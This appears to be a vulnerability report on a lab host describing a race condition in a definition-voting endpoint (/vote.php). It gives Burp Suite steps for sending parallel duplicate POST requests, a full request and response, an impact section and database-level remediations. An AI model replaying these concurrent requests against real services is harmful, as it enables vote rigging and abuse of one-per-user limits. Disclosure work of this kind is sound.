## Title
Urban Dictionary - Race Condition in Definition Voting Multiplier

## Description
**Affected URL:** https://cablej.pwnedbox.site/vote.php (initiated from https://cablej.pwnedbox.site/index.php)

A Race Condition vulnerability exists in the definition voting endpoint (`/vote.php`) on `cablej.pwnedbox.site`. Authenticated users are intended to cast a single upvote or downvote per definition (`defid`). However, the server fails to lock or atomically validate whether the user has already voted on the definition before incrementing the vote counter. By sending multiple concurrent `POST /vote.php` requests in parallel, an attacker can cast multiple votes from a single account and artificially inflate a definition's upvote or downvote count.

## Steps to Reproduce
1. Log in to `https://cablej.pwnedbox.site/index.php` and note the current upvote count on a definition (e.g., `1846` upvotes for *"Hangry"*, `defid=1`).
2. Click the upvote button and intercept the resulting `POST /vote.php` request (`defid=1`, `direction=up`) in a proxy tool (e.g., Burp Suite).
3. Duplicate the captured request across multiple Repeater tabs (e.g., 31 requests) and send the entire group simultaneously using **Send group (parallel)** (HTTP/2 single-packet attack).
4. Refresh `https://cablej.pwnedbox.site/index.php` and observe that the upvote count increases by multiple votes instead of one (jumping from `1846` to `1853`).

## POC (Proof of Concept)
**Target Endpoint:** `https://cablej.pwnedbox.site/vote.php`

**HTTP Request (Sent Concurrently in Parallel):**
```http
POST /vote.php HTTP/2
Host: cablej.pwnedbox.site
Cookie: PHPSESSID=307019ba064247c23ff24684a7c66f77
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryldHLCrCl6CWlclhx
Content-Length: 235
Origin: [https://cablej.pwnedbox.site](https://cablej.pwnedbox.site)
Referer: [https://cablej.pwnedbox.site/index.php](https://cablej.pwnedbox.site/index.php)

------WebKitFormBoundaryldHLCrCl6CWlclhx
Content-Disposition: form-data; name="defid"

1
------WebKitFormBoundaryldHLCrCl6CWlclhx
Content-Disposition: form-data; name="direction"

up
------WebKitFormBoundaryldHLCrCl6CWlclhx--
```

**HTTP Response (Inflated Vote Counter):**
```json
{
    "status": 200,
    "success": true,
    "defid": 1,
    "direction": "up",
    "user_vote": "up",
    "up": 1853,
    "down": 117
}
```

**Visual Evidence:**
- Definition page (`cablej.pwnedbox.site/index.php`) showing the initial vote count of `1846` upvotes and `117` downvotes before triggering the race condition.
  <img width="1902" height="586" alt="Screenshot 2026-11-30 154457" src="https://github.com/user-attachments/assets/5948bbfb-e5e9-41d1-ae78-f6d3f2dc8b85" /><br><br>

- Burp Suite Repeater sending a group of 31 parallel `POST /vote.php` requests and receiving `"status": 200`, `"success": true`, and `"up": 1853`.
  <img width="1891" height="626" alt="image" src="https://github.com/user-attachments/assets/4b9e3e17-0b7c-4e5a-9502-161eb4a0a34f" /><br><br>

- Updated definition page displaying `1853` upvotes from a single user account (+7 votes instead of +1).
  <img width="1902" height="632" alt="image" src="https://github.com/user-attachments/assets/4bd43ae0-f1c0-42c3-a7e7-e6dfabd1b459" /><br>


## Impact
Because the vote state validation suffers from a Time-of-Check to Time-of-Use (TOCTOU) flaw:
- **Poll & Ranking Manipulation:** Attackers can artificially boost favored definitions to the top of search results or downvote competing entries using a single account.
- **Platform Content Integrity:** Undermines community-driven moderation and voting accuracy across the dictionary platform.

## Remediation
1. **Enforce Database Uniqueness Constraints:** Add a composite `UNIQUE` constraint on `(user_id, defid)` in the `votes` table so the database strictly prevents multiple vote records per user and definition.
2. **Use Atomic Transactions & Row Locking:** Wrap the vote lookup, insertion/update, and counter adjustment inside a single database transaction using `SELECT ... FOR UPDATE` on the user's vote row (or an atomic `INSERT ... ON DUPLICATE KEY UPDATE`).
3. **Derive Vote Totals Dynamically:** Calculate upvote and downvote totals directly from distinct rows in the `votes` table (`COUNT(*) WHERE direction = 'up'`) rather than incrementing a standalone counter column on every request.
